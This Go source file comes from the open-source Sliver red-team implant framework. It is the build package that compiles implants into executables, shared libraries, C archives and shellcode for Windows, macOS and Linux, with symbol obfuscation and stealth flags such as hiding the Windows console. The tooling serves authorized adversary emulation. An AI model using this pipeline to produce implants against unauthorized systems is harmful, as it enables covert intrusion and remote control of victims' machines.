package generate

/*
	Sliver Implant Framework
	Copyright (C) 2019  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha256"
	"debug/elf"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"os"
	"os/exec"
	"path"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"text/template"

	"github.com/bishopfox/sliver/implant/sliver"
	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/server/assets"
	buildcompiler "github.com/bishopfox/sliver/server/build/compiler"
	"github.com/bishopfox/sliver/server/build/core/workspace"
	"github.com/bishopfox/sliver/server/certs"
	"github.com/bishopfox/sliver/server/configs"
	"github.com/bishopfox/sliver/server/cryptography"
	"github.com/bishopfox/sliver/server/db/models"
	"github.com/bishopfox/sliver/server/encoders"
	"github.com/bishopfox/sliver/server/gogo"
	"github.com/bishopfox/sliver/server/gogo/goname"
	"github.com/bishopfox/sliver/server/log"
	"github.com/bishopfox/sliver/util"
	utilEncoders "github.com/bishopfox/sliver/util/encoders"
	"github.com/bishopfox/sliver/util/protogen"
	"github.com/sliverarmory/beignet"
	"github.com/sliverarmory/malasada"
	"golang.org/x/mod/module"
	"golang.org/x/text/cases"
	"golang.org/x/text/language"
	"google.golang.org/protobuf/encoding/protojson"
)

var (
	buildLog = log.NamedLogger("generate", "build")

	// SupportedCompilerTargets - Supported compiler targets
	SupportedCompilerTargets = map[string]bool{
		"darwin/amd64":  true,
		"darwin/arm64":  true,
		"linux/386":     true,
		"linux/amd64":   true,
		"linux/arm64":   true,
		"windows/386":   true,
		"windows/amd64": true,
		"windows/arm64": true,
	}
)

const (
	// WINDOWS OS
	WINDOWS = "windows"

	// DARWIN / MacOS
	DARWIN = "darwin"

	// LINUX OS
	LINUX = "linux"

	clientsDirName = "clients"
	sliversDirName = "slivers"

	// DefaultReconnectInterval - In seconds
	DefaultReconnectInterval = 60
	// DefaultMTLSLPort - Default listen port
	DefaultMTLSLPort = 8888
	// DefaultHTTPLPort - Default HTTP listen port
	DefaultHTTPLPort = 443 // Assume SSL, it'll fallback
	// DefaultPollInterval - In seconds
	DefaultPollInterval = 1

	// DefaultSuffix - Indicates a platform independent src file
	DefaultSuffix = "_default.go"

	// *** Default ***

	// SliverCC64EnvVar - Environment variable that can specify the 64 bit mingw path
	SliverCC64EnvVar = "SLIVER_CC_64"
	// SliverCC32EnvVar - Environment variable that can specify the 32 bit mingw path
	SliverCC32EnvVar = "SLIVER_CC_32"

	// SliverCXX64EnvVar - Environment variable that can specify the 64 bit mingw path
	SliverCXX64EnvVar = "SLIVER_CXX_64"
	// SliverCXX32EnvVar - Environment variable that can specify the 32 bit mingw path
	SliverCXX32EnvVar = "SLIVER_CXX_32"

	// *** Platform Specific ***

	// SliverPlatformCC64EnvVar - Environment variable that can specify the 64 bit mingw path
	SliverPlatformCC64EnvVar = "SLIVER_%s_CC_64"
	// SliverPlatformCC32EnvVar - Environment variable that can specify the 32 bit mingw path
	SliverPlatformCC32EnvVar = "SLIVER_%s_CC_32"
	// SliverPlatformCXX64EnvVar - Environment variable that can specify the 64 bit mingw path
	SliverPlatformCXX64EnvVar = "SLIVER_%s_CXX_64"
	// SliverPlatformCXX32EnvVar - Environment variable that can specify the 32 bit mingw path
	SliverPlatformCXX32EnvVar = "SLIVER_%s_CXX_32"
)

func isZigCC(cc string) bool {
	cc = strings.TrimSpace(cc)
	if cc == "" {
		return false
	}
	parts := strings.Fields(cc)
	if len(parts) == 0 {
		return false
	}
	// We typically set CC as: "<zigpath> cc -target <triple>"
	if filepath.Base(parts[0]) == "zig" && len(parts) >= 2 && parts[1] == "cc" {
		return true
	}
	// Fallback: user-provided CC might not match our canonical format.
	return strings.Contains(cc, "zig cc")
}

func isZigCompilerCmd(cmd string) bool {
	cmd = strings.TrimSpace(cmd)
	if cmd == "" {
		return false
	}
	parts := strings.Fields(cmd)
	if len(parts) == 0 {
		return false
	}
	// We typically set CC/CXX as: "<zigpath> cc|c++ -target <triple>"
	if filepath.Base(parts[0]) == "zig" && len(parts) >= 2 && (parts[1] == "cc" || parts[1] == "c++") {
		return true
	}
	// Fallback: user-provided compilers might not match our canonical format.
	return strings.Contains(cmd, "zig cc") || strings.Contains(cmd, "zig c++")
}

func ensureZigPrefixMap(cmd string) string {
	if !isZigCompilerCmd(cmd) {
		return cmd
	}
	zigDir := assets.GetZigDir()
	if zigDir == "" {
		return cmd
	}
	mapPrefix := fmt.Sprintf("-fdebug-prefix-map=%s=", zigDir)
	if strings.Contains(cmd, mapPrefix) {
		return cmd
	}
	return strings.TrimSpace(cmd + fmt.Sprintf(" -fdebug-prefix-map=%s=/zig", zigDir))
}

func appendToLDFlags(ldflags []string, extra string) []string {
	extra = strings.TrimSpace(extra)
	if extra == "" {
		return ldflags
	}
	if len(ldflags) == 0 {
		return []string{extra}
	}
	if len(ldflags) == 1 {
		if strings.TrimSpace(ldflags[0]) == "" {
			ldflags[0] = extra
			return ldflags
		}
		ldflags[0] = strings.TrimSpace(ldflags[0] + " " + extra)
		return ldflags
	}
	// go build only accepts a single argument for -ldflags, but callers may have
	// mistakenly provided multiple. Coalesce into one string.
	joined := strings.TrimSpace(strings.Join(ldflags, " "))
	if joined == "" {
		joined = extra
	} else {
		joined = joined + " " + extra
	}
	return []string{joined}
}

// applyCompactExecutableFunctionAlignment removes unnecessary padding between
// functions in non-debug obfuscated executables. Go's linker keeps explicit
// per-symbol alignments, so functions that require them remain aligned.
func applyCompactExecutableFunctionAlignment(config *clientpb.ImplantConfig, ldflags []string) []string {
	if config.Debug || !config.ObfuscateSymbols {
		return ldflags
	}
	switch config.GOARCH {
	case "amd64":
		return appendToLDFlags(ldflags, "-funcalign=1")
	default:
		return ldflags
	}
}

const linuxShellcodeBuildIDLDFlag = "-extldflags=-Wl,--build-id"

func applyLinuxShellcodeBuildID(ldflags []string) []string {
	// Garble removes Go's build ID. With Go 1.27, a native GNU c-shared link
	// then has neither PT_NOTE nor PT_PHDR, leaving Malasada one program header
	// short when it adds its entry stub, interpreter, and PT_PHDR. Ask the
	// external linker for its own build-id note so Malasada has a PT_NOTE to
	// repurpose without changing implant source or Malasada's conversion logic.
	return appendToLDFlags(ldflags, linuxShellcodeBuildIDLDFlag)
}

func applyZigStaticLinking(goConfig *gogo.GoConfig, buildmode string, ldflags []string) (updated []string, enabled bool) {
	if goConfig == nil {
		return ldflags, false
	}
	if goConfig.GOOS != LINUX {
		return ldflags, false
	}
	if !isZigCC(goConfig.CC) {
		return ldflags, false
	}
	// zig/clang treats `-static` + `-shared` as "build a static archive", which
	// results in an ar archive misnamed as ".so". Never force `-static` for
	// c-shared builds.
	if buildmode == "c-shared" {
		return ldflags, false
	}
	// Force a fully static link for Linux executables when using zig. This keeps
	// cross-compiled artifacts self-contained.
	ldflags = appendToLDFlags(ldflags, "-linkmode=external -extldflags=-static")
	return ldflags, true
}

func sanitizeZigForBuild(goConfig *gogo.GoConfig, buildmode string) {
	if goConfig == nil {
		return
	}
	// Always apply the prefix-map flags to any zig toolchain we invoke so we
	// don't leak the Sliver-managed zig root dir (often under ~/.sliver/zig) into
	// build artifacts.
	goConfig.CC = ensureZigPrefixMap(goConfig.CC)
	goConfig.CXX = ensureZigPrefixMap(goConfig.CXX)

	if goConfig.GOOS != LINUX || buildmode != "c-shared" || !isZigCC(goConfig.CC) {
		return
	}

	// Ensure we don't accidentally carry a user-provided `-static` into a shared
	// object link (zig would emit an ar archive).
	stripStatic := func(cmd string) string {
		parts := strings.Fields(cmd)
		if len(parts) == 0 {
			return cmd
		}
		out := make([]string, 0, len(parts))
		for _, p := range parts {
			if p == "-static" {
				continue
			}
			out = append(out, p)
		}
		return strings.Join(out, " ")
	}
	goConfig.CC = stripStatic(goConfig.CC)
	goConfig.CXX = stripStatic(goConfig.CXX)

	// zig's default linux toolchain target in Sliver is musl, which is great for
	// static executables. For shared objects, musl shared libraries are rarely
	// present on the target. Prefer a glibc target for shared objects.
	goConfig.CC = strings.ReplaceAll(goConfig.CC, "-linux-musl", "-linux-gnu")
	goConfig.CXX = strings.ReplaceAll(goConfig.CXX, "-linux-musl", "-linux-gnu")
}

func validateELFSharedObject(path string, requireFullyStatic bool) error {
	f, err := os.Open(path)
	if err != nil {
		return err
	}
	defer f.Close()

	// Sniff common mis-builds first for clearer errors.
	var hdr [8]byte
	n, err := io.ReadFull(f, hdr[:])
	if err != nil && err != io.ErrUnexpectedEOF {
		return err
	}
	if 8 <= n && bytes.HasPrefix(hdr[:], []byte("!<arch>\n")) {
		return fmt.Errorf("output %q is an ar archive (expected an ELF shared object). This usually means the build used -buildmode=c-archive or zig was invoked with -static while linking a shared object", path)
	}
	if n < 4 || !bytes.Equal(hdr[:4], []byte{0x7f, 'E', 'L', 'F'}) {
		return fmt.Errorf("output %q does not look like an ELF file", path)
	}

	ef, err := elf.NewFile(f)
	if err != nil {
		return err
	}
	if ef.Type != elf.ET_DYN {
		return fmt.Errorf("output %q is not an ELF shared object (ET_DYN), got %v", path, ef.Type)
	}

	if requireFullyStatic {
		needed, err := ef.DynString(elf.DT_NEEDED)
		if err != nil {
			return fmt.Errorf("failed to read DT_NEEDED from %q: %w", path, err)
		}
		if len(needed) != 0 {
			return fmt.Errorf("output %q is not fully static (DT_NEEDED=%v); this usually means zig did not link statically", path, needed)
		}
	}

	return nil
}

// GetSliversDir - Get the binary directory
func GetSliversDir() string {
	appDir := assets.GetRootAppDir()
	sliversDir := filepath.Join(appDir, sliversDirName)
	if _, err := os.Stat(sliversDir); os.IsNotExist(err) {
		buildLog.Debugf("Creating bin directory: %s", sliversDir)
		err = os.MkdirAll(sliversDir, 0700)
		if err != nil {
			buildLog.Fatal(err)
		}
	}
	return sliversDir
}

// -----------------------
// Sliver Generation Code
// -----------------------

// SliverShellcode - Generates a sliver shellcode (Windows: Donut, macOS: beignet, Linux: malasada)
func SliverShellcode(name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (string, error) {
	return SliverShellcodeContext(context.Background(), name, build, config, pbC2Implant)
}

// SliverShellcodeContext builds shellcode with a cancelable compiler invocation.
func SliverShellcodeContext(ctx context.Context, name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (string, error) {
	switch config.GOOS {
	case WINDOWS:
		return windowsShellcode(ctx, name, build, config, pbC2Implant)
	case DARWIN:
		return darwinShellcode(ctx, name, build, config, pbC2Implant)
	case LINUX:
		return linuxShellcode(ctx, name, build, config, pbC2Implant)
	}
	return "", fmt.Errorf("shellcode format is not supported on %s", config.GOOS)
}

func linuxShellcode(ctx context.Context, name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (output string, buildErr error) {
	if config.GOARCH != "amd64" && config.GOARCH != "arm64" {
		return "", fmt.Errorf("linux shellcode format not supported on %s architecture", config.GOARCH)
	}
	if len(config.Exports) == 0 {
		return "", fmt.Errorf("linux shellcode requires at least one export symbol")
	}

	appDir := assets.GetRootAppDir()

	var cc string
	var cxx string
	if runtime.GOOS != config.GOOS || runtime.GOARCH != config.GOARCH {
		buildLog.Debugf("Cross-compiling from %s/%s to %s/%s", runtime.GOOS, runtime.GOARCH, config.GOOS, config.GOARCH)
		cc, cxx = findCrossCompilers(config.GOOS, config.GOARCH)
	}

	goConfig := &gogo.GoConfig{
		CGO: "1",
		CC:  cc,
		CXX: cxx,

		GOOS:       config.GOOS,
		GOARCH:     config.GOARCH,
		GOCACHE:    gogo.GetGoCache(appDir),
		GOMODCACHE: gogo.GetGoModCache(appDir),
		GOROOT:     gogo.GetGoRootDir(appDir),
		GOPROXY:    getGoProxy(),
		HTTPPROXY:  getGoHttpProxy(),
		HTTPSPROXY: getGoHttpsProxy(),

		Obfuscation: config.ObfuscateSymbols,
		GOGARBLE:    allGoPrivate,
	}
	sanitizeZigForBuild(goConfig, "c-shared")
	buildLog.Infof(" CC: %s", goConfig.CC)
	buildLog.Infof("CXX: %s", goConfig.CXX)

	config.IsSharedLib = true
	pkgPath, err := renderSliverGoCode(ctx, name, build, config, goConfig, pbC2Implant)
	if err != nil {
		return "", err
	}
	defer cleanupFailedSliverWorkspace(goConfig, config, name, &buildErr)

	soDest := filepath.Join(goConfig.ProjectDir, "bin", filepath.Base(name)+".intermediate.so")
	defer func() { _ = os.Remove(soDest) }()

	tags := []string{}
	if config.NetGoEnabled {
		tags = append(tags, "netgo")
	}
	ldflags := []string{""} // Garble will automatically add "-s -w -buildid="
	ldflags = applyLinuxShellcodeBuildID(ldflags)
	ldflags, wantStaticSO := applyZigStaticLinking(goConfig, "c-shared", ldflags)
	gcFlags := ""
	asmFlags := ""
	_, err = buildcompiler.Default().Build(ctx, buildcompiler.GoDriverID, buildcompiler.Request{
		GoConfig: *goConfig, SourceDir: pkgPath, Destination: soDest, BuildMode: "c-shared",
		Tags: tags, LDFlags: ldflags, GCFlags: gcFlags, ASMFlags: asmFlags,
		MaterialPath: sliverMaterialPath(goConfig),
	})
	if err != nil {
		return "", err
	}
	if goConfig.GOOS == LINUX {
		if err := validateELFSharedObject(soDest, wantStaticSO); err != nil {
			return "", err
		}
	}

	compress := false
	if config.ShellcodeConfig != nil && config.ShellcodeConfig.Compress == 2 {
		compress = true
	}
	shellcodeBin, err := malasada.ConvertSharedObject(soDest, config.Exports[0], compress)
	if err != nil {
		return "", err
	}
	shellcodeDest := filepath.Join(goConfig.ProjectDir, "bin", filepath.Base(name))
	shellcodeDest += ".bin"

	err = os.WriteFile(shellcodeDest, shellcodeBin, 0600)
	if err != nil {
		return "", err
	}

	return shellcodeDest, nil
}

func darwinShellcode(ctx context.Context, name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (output string, buildErr error) {
	if config.GOARCH != "arm64" {
		return "", fmt.Errorf("darwin shellcode format not supported on %s architecture", config.GOARCH)
	}
	if len(config.Exports) == 0 {
		return "", fmt.Errorf("darwin shellcode requires at least one export symbol")
	}

	appDir := assets.GetRootAppDir()

	var cc string
	var cxx string
	if runtime.GOOS != config.GOOS || runtime.GOARCH != config.GOARCH {
		buildLog.Debugf("Cross-compiling from %s/%s to %s/%s", runtime.GOOS, runtime.GOARCH, config.GOOS, config.GOARCH)
		cc, cxx = findCrossCompilers(config.GOOS, config.GOARCH)
	}

	goConfig := &gogo.GoConfig{
		CGO: "1",
		CC:  cc,
		CXX: cxx,

		GOOS:       config.GOOS,
		GOARCH:     config.GOARCH,
		GOCACHE:    gogo.GetGoCache(appDir),
		GOMODCACHE: gogo.GetGoModCache(appDir),
		GOROOT:     gogo.GetGoRootDir(appDir),
		GOPROXY:    getGoProxy(),
		HTTPPROXY:  getGoHttpProxy(),
		HTTPSPROXY: getGoHttpsProxy(),

		Obfuscation: config.ObfuscateSymbols,
		GOGARBLE:    allGoPrivate,
	}

	config.IsSharedLib = true
	pkgPath, err := renderSliverGoCode(ctx, name, build, config, goConfig, pbC2Implant)
	if err != nil {
		return "", err
	}
	defer cleanupFailedSliverWorkspace(goConfig, config, name, &buildErr)

	dylibDest := filepath.Join(goConfig.ProjectDir, "bin", filepath.Base(name)+".intermediate.dylib")
	defer func() { _ = os.Remove(dylibDest) }()

	tags := []string{}
	if config.NetGoEnabled {
		tags = append(tags, "netgo")
	}
	ldflags := []string{""} // Garble will automatically add "-s -w -buildid="
	// Keep those for potential later use
	gcFlags := ""
	asmFlags := ""
	_, err = buildcompiler.Default().Build(ctx, buildcompiler.GoDriverID, buildcompiler.Request{
		GoConfig: *goConfig, SourceDir: pkgPath, Destination: dylibDest, BuildMode: "c-shared",
		Tags: tags, LDFlags: ldflags, GCFlags: gcFlags, ASMFlags: asmFlags,
		MaterialPath: sliverMaterialPath(goConfig),
	})
	if err != nil {
		return "", err
	}

	dylibData, err := os.ReadFile(dylibDest)
	if err != nil {
		return "", err
	}
	compress := false
	if config.ShellcodeConfig != nil && config.ShellcodeConfig.Compress == 2 {
		compress = true
	}
	shellcodeBin, err := beignet.DylibToShellcode(dylibData, beignet.Options{
		EntrySymbol: config.Exports[0],
		Compress:    compress,
	})
	if err != nil {
		return "", err
	}

	shellcodeDest := filepath.Join(goConfig.ProjectDir, "bin", filepath.Base(name))
	shellcodeDest += ".bin"

	err = os.WriteFile(shellcodeDest, shellcodeBin, 0600)
	if err != nil {
		return "", err
	}

	return shellcodeDest, err

}

func windowsShellcode(ctx context.Context, name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (output string, buildErr error) {
	if config.GOARCH != "amd64" && config.GOARCH != "386" {
		return "", fmt.Errorf("windows shellcode format is only supported for amd64 and 386 architectures")
	}

	appDir := assets.GetRootAppDir()
	goConfig := &gogo.GoConfig{
		CGO: "0",

		GOOS:       config.GOOS,
		GOARCH:     config.GOARCH,
		GOCACHE:    gogo.GetGoCache(appDir),
		GOMODCACHE: gogo.GetGoModCache(appDir),
		GOROOT:     gogo.GetGoRootDir(appDir),
		GOPROXY:    getGoProxy(),
		HTTPPROXY:  getGoHttpProxy(),
		HTTPSPROXY: getGoHttpsProxy(),

		Obfuscation: config.ObfuscateSymbols,
		GOGARBLE:    allGoPrivate,
	}
	pkgPath, err := renderSliverGoCode(ctx, name, build, config, goConfig, pbC2Implant)
	if err != nil {
		return "", err
	}
	defer cleanupFailedSliverWorkspace(goConfig, config, name, &buildErr)

	dest := filepath.Join(goConfig.ProjectDir, "bin", filepath.Base(name))
	dest += ".bin"

	// if the destination already exists, delete it
	if _, err := os.Stat(dest); err == nil {
		os.Remove(dest)
	}

	tags := []string{}
	if config.NetGoEnabled {
		tags = append(tags, "netgo")
	}
	ldflags := []string{""} // Garble will automatically add "-s -w -buildid="
	if !config.Debug && goConfig.GOOS == WINDOWS {
		ldflags[0] += " -H=windowsgui"
	}
	// Keep those for potential later use
	gcFlags := ""
	asmFlags := ""
	_, err = buildcompiler.Default().Build(ctx, buildcompiler.GoDriverID, buildcompiler.Request{
		GoConfig: *goConfig, SourceDir: pkgPath, Destination: dest, BuildMode: "pie",
		Tags: tags, LDFlags: ldflags, GCFlags: gcFlags, ASMFlags: asmFlags,
		MaterialPath: sliverMaterialPath(goConfig),
	})
	if err != nil {
		return "", err
	}
	shellcode, err := DonutShellcodeFromFile(dest, config.GOARCH, false, "", "", "", config.ShellcodeConfig)
	if err != nil {
		return "", err
	}
	err = os.WriteFile(dest, shellcode, 0600)
	if err != nil {
		return "", err
	}
	config.Format = clientpb.OutputFormat_SHELLCODE

	return dest, err

}

// SliverSharedLibrary - Generates a sliver shared library (DLL/dylib/so) binary
func SliverSharedLibrary(name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (string, error) {
	return SliverCoreAdapter{}.SharedLibrary(context.Background(), name, build, config, pbC2Implant)
}

// SharedLibrary compiles a Sliver dynamic library through the compiler driver.
func (SliverCoreAdapter) SharedLibrary(ctx context.Context, name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (output string, buildErr error) {
	appDir := assets.GetRootAppDir()

	var cc string
	var cxx string
	if runtime.GOOS != config.GOOS || runtime.GOARCH != config.GOARCH {
		buildLog.Debugf("Cross-compiling from %s/%s to %s/%s", runtime.GOOS, runtime.GOARCH, config.GOOS, config.GOARCH)
		cc, cxx = findCrossCompilers(config.GOOS, config.GOARCH)
	}

	buildLog.Infof(" CC: %s", cc)
	buildLog.Infof("CXX: %s", cxx)

	goConfig := &gogo.GoConfig{
		CGO: "1",
		CC:  cc,
		CXX: cxx,

		GOOS:       config.GOOS,
		GOARCH:     config.GOARCH,
		GOCACHE:    gogo.GetGoCache(appDir),
		GOMODCACHE: gogo.GetGoModCache(appDir),
		GOROOT:     gogo.GetGoRootDir(appDir),
		GOPROXY:    getGoProxy(),
		HTTPPROXY:  getGoHttpProxy(),
		HTTPSPROXY: getGoHttpsProxy(),

		Obfuscation: config.ObfuscateSymbols,
		GOGARBLE:    allGoPrivate,
	}
	sanitizeZigForBuild(goConfig, "c-shared")
	buildLog.Infof(" CC: %s", goConfig.CC)
	buildLog.Infof("CXX: %s", goConfig.CXX)

	pkgPath, err := renderSliverGoCode(ctx, name, build, config, goConfig, pbC2Implant)
	if err != nil {
		return "", err
	}
	defer cleanupFailedSliverWorkspace(goConfig, config, name, &buildErr)

	dest := filepath.Join(goConfig.ProjectDir, "bin", filepath.Base(name))
	if goConfig.GOOS == WINDOWS {
		dest += ".dll"
	}
	if goConfig.GOOS == DARWIN {
		dest += ".dylib"
	}
	if goConfig.GOOS == LINUX {
		dest += ".so"
	}

	tags := []string{}
	if config.NetGoEnabled {
		tags = append(tags, "netgo")
	}
	ldflags := []string{""} // Garble will automatically add "-s -w -buildid="
	ldflags, wantStaticSO := applyZigStaticLinking(goConfig, "c-shared", ldflags)
	if !config.Debug && goConfig.GOOS == WINDOWS {
		ldflags[0] += " -H=windowsgui"
	}

	// Keep those for potential later use
	gcFlags := ""
	asmFlags := ""
	_, err = buildcompiler.Default().Build(ctx, buildcompiler.GoDriverID, buildcompiler.Request{
		GoConfig: *goConfig, SourceDir: pkgPath, Destination: dest, BuildMode: "c-shared",
		Tags: tags, LDFlags: ldflags, GCFlags: gcFlags, ASMFlags: asmFlags,
		MaterialPath: sliverMaterialPath(goConfig),
	})
	if err != nil {
		return "", err
	}
	if goConfig.GOOS == LINUX {
		if err := validateELFSharedObject(dest, wantStaticSO); err != nil {
			return "", err
		}
	}

	return dest, err
}

func zipFiles(dest string, files ...string) error {
	if len(files) == 0 || len(files) > 64 {
		return fmt.Errorf("invalid archive input count %d", len(files))
	}
	outFile, err := os.CreateTemp(filepath.Dir(dest), ".archive-*.zip")
	if err != nil {
		return err
	}
	defer func() { _ = os.Remove(outFile.Name()) }()
	if err := outFile.Chmod(0600); err != nil {
		_ = outFile.Close()
		return err
	}

	zipWriter := zip.NewWriter(outFile)
	if err := writeZipMembers(zipWriter, files); err != nil {
		_ = zipWriter.Close()
		_ = outFile.Close()
		return err
	}
	if err := zipWriter.Close(); err != nil {
		_ = outFile.Close()
		return fmt.Errorf("finish archive: %w", err)
	}
	if err := outFile.Sync(); err != nil {
		_ = outFile.Close()
		return err
	}
	if err := outFile.Close(); err != nil {
		return err
	}
	return os.Rename(outFile.Name(), dest)
}

func writeZipMembers(zipWriter *zip.Writer, files []string) error {
	seen := make(map[string]bool, len(files))
	var total int64

	for _, filePath := range files {
		name := filepath.Base(filePath)
		key := strings.ToLower(name)
		if name == "." || name == ".." || seen[key] {
			return fmt.Errorf("duplicate or invalid archive member %q", name)
		}
		seen[key] = true
		info, err := os.Lstat(filePath)
		if err != nil || !info.Mode().IsRegular() || info.Size() < 0 || info.Size() > 512<<20-total {
			return fmt.Errorf("archive input %q is missing, nonregular, or too large", name)
		}
		total += info.Size()
		if err := writeZipMember(zipWriter, filePath, name, info.Size()); err != nil {
			return err
		}
	}
	return nil
}

func writeZipMember(zipWriter *zip.Writer, path, name string, size int64) error {
	inFile, err := os.Open(path)
	if err != nil {
		return err
	}
	defer func() { _ = inFile.Close() }()
	fileWriter, err := zipWriter.Create(name)
	if err != nil {
		return err
	}
	copied, err := io.CopyN(fileWriter, inFile, size)
	if err != nil {
		return fmt.Errorf("copy archive input %q: %w", name, err)
	}
	if copied != size {
		return fmt.Errorf("copy archive input %q: %w", name, io.ErrUnexpectedEOF)
	}
	return nil
}

// SliverArchive - Generates a sliver c-archive bundle (.a and .h)
func SliverArchive(name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (string, error) {
	return SliverCoreAdapter{}.Archive(context.Background(), name, build, config, pbC2Implant)
}

// Archive compiles a Sliver C archive and packages its header in a ZIP.
func (SliverCoreAdapter) Archive(ctx context.Context, name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (output string, buildErr error) {
	appDir := assets.GetRootAppDir()

	var cc string
	var cxx string
	if runtime.GOOS != config.GOOS || runtime.GOARCH != config.GOARCH {
		buildLog.Debugf("Cross-compiling from %s/%s to %s/%s", runtime.GOOS, runtime.GOARCH, config.GOOS, config.GOARCH)
		cc, cxx = findCrossCompilers(config.GOOS, config.GOARCH)
	}

	buildLog.Infof(" CC: %s", cc)
	buildLog.Infof("CXX: %s", cxx)

	goConfig := &gogo.GoConfig{
		CGO: "1",
		CC:  cc,
		CXX: cxx,

		GOOS:       config.GOOS,
		GOARCH:     config.GOARCH,
		GOCACHE:    gogo.GetGoCache(appDir),
		GOMODCACHE: gogo.GetGoModCache(appDir),
		GOROOT:     gogo.GetGoRootDir(appDir),
		GOPROXY:    getGoProxy(),
		HTTPPROXY:  getGoHttpProxy(),
		HTTPSPROXY: getGoHttpsProxy(),

		Obfuscation: config.ObfuscateSymbols,
		GOGARBLE:    allGoPrivate,
	}
	sanitizeZigForBuild(goConfig, "c-archive")
	buildLog.Infof(" CC: %s", goConfig.CC)
	buildLog.Infof("CXX: %s", goConfig.CXX)

	config.IsSharedLib = true
	pkgPath, err := renderSliverGoCode(ctx, name, build, config, goConfig, pbC2Implant)
	if err != nil {
		return "", err
	}
	defer cleanupFailedSliverWorkspace(goConfig, config, name, &buildErr)

	dest := filepath.Join(goConfig.ProjectDir, "bin", filepath.Base(name))
	dest += ".a"
	headerDest := strings.TrimSuffix(dest, filepath.Ext(dest)) + ".h"
	zipDest := strings.TrimSuffix(dest, filepath.Ext(dest)) + ".zip"
	mainHeaderDest := filepath.Join(pkgPath, "main.h")

	tags := []string{}
	if config.NetGoEnabled {
		tags = append(tags, "netgo")
	}
	ldflags := []string{""} // Garble will automatically add "-s -w -buildid="

	// Keep those for potential later use
	gcFlags := ""
	asmFlags := ""
	_, err = buildcompiler.Default().Build(ctx, buildcompiler.GoDriverID, buildcompiler.Request{
		GoConfig: *goConfig, SourceDir: pkgPath, Destination: dest, BuildMode: "c-archive",
		Tags: tags, LDFlags: ldflags, GCFlags: gcFlags, ASMFlags: asmFlags,
		MaterialPath: sliverMaterialPath(goConfig),
	})
	if err != nil {
		return "", err
	}
	if _, err := os.Stat(headerDest); err != nil {
		return "", err
	}
	if _, err := os.Stat(mainHeaderDest); err != nil {
		return "", err
	}
	if strings.EqualFold(filepath.Base(headerDest), filepath.Base(mainHeaderDest)) {
		// A core named "main" yields two distinct headers with the same ZIP
		// member name. Keep the generated header's familiar name and give the
		// source header a stable alternate name.
		mainHeader, err := os.ReadFile(mainHeaderDest)
		if err != nil {
			return "", err
		}
		alternate := filepath.Join(goConfig.ProjectDir, "bin", "sliver-source-main.h")
		if err := os.WriteFile(alternate, mainHeader, 0600); err != nil {
			return "", err
		}
		mainHeaderDest = alternate
	}

	err = zipFiles(zipDest, dest, headerDest, mainHeaderDest)
	if err != nil {
		return "", err
	}

	return zipDest, err
}

// SliverExecutable - Generates a sliver executable binary
func SliverExecutable(name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (string, error) {
	return SliverCoreAdapter{}.Executable(context.Background(), name, build, config, pbC2Implant)
}

// Executable compiles a Sliver executable through the compiler driver.
func (SliverCoreAdapter) Executable(ctx context.Context, name string, build *clientpb.ImplantBuild, config *clientpb.ImplantConfig, pbC2Implant *clientpb.HTTPC2ImplantConfig) (output string, buildErr error) {
	appDir := assets.GetRootAppDir()

	goConfig := &gogo.GoConfig{
		CGO:        "0",
		GOOS:       config.GOOS,
		GOARCH:     config.GOARCH,
		GOROOT:     gogo.GetGoRootDir(appDir),
		GOCACHE:    gogo.GetGoCache(appDir),
		GOMODCACHE: gogo.GetGoModCache(appDir),
		GOPROXY:    getGoProxy(),
		HTTPPROXY:  getGoHttpProxy(),
		HTTPSPROXY: getGoHttpsProxy(),

		Obfuscation: config.ObfuscateSymbols,
		GOGARBLE:    allGoPrivate,
	}

	pkgPath, err := renderSliverGoCode(ctx, name, build, config, goConfig, pbC2Implant)
	if err != nil {
		return "", err
	}
	defer cleanupFailedSliverWorkspace(goConfig, config, name, &buildErr)

	dest := filepath.Join(goConfig.ProjectDir, "bin", filepath.Base(name))
	if goConfig.GOOS == WINDOWS {
		dest += ".exe"
	}
	tags := []string{}
	if config.NetGoEnabled {
		tags = append(tags, "netgo")
	}
	ldflags := []string{""} // Garble will automatically add "-s -w -buildid="
	if !config.Debug && !config.ObfuscateSymbols {
		ldflags[0] = "-s -w"
	}
	if !config.Debug && goConfig.GOOS == WINDOWS {
		ldflags[0] += " -H=windowsgui"
	}
	gcFlags := ""
	asmFlags := ""
	if config.Debug {
		gcFlags = "all=-N -l"
		ldflags = []string{}
	}
	ldflags = applyCompactExecutableFunctionAlignment(config, ldflags)
	_, err = buildcompiler.Default().Build(ctx, buildcompiler.GoDriverID, buildcompiler.Request{
		GoConfig: *goConfig, SourceDir: pkgPath, Destination: dest,
		Tags: tags, LDFlags: ldflags, GCFlags: gcFlags, ASMFlags: asmFlags,
		MaterialPath: sliverMaterialPath(goConfig),
	})
	if err != nil {
		return "", err
	}

	return dest, err
}

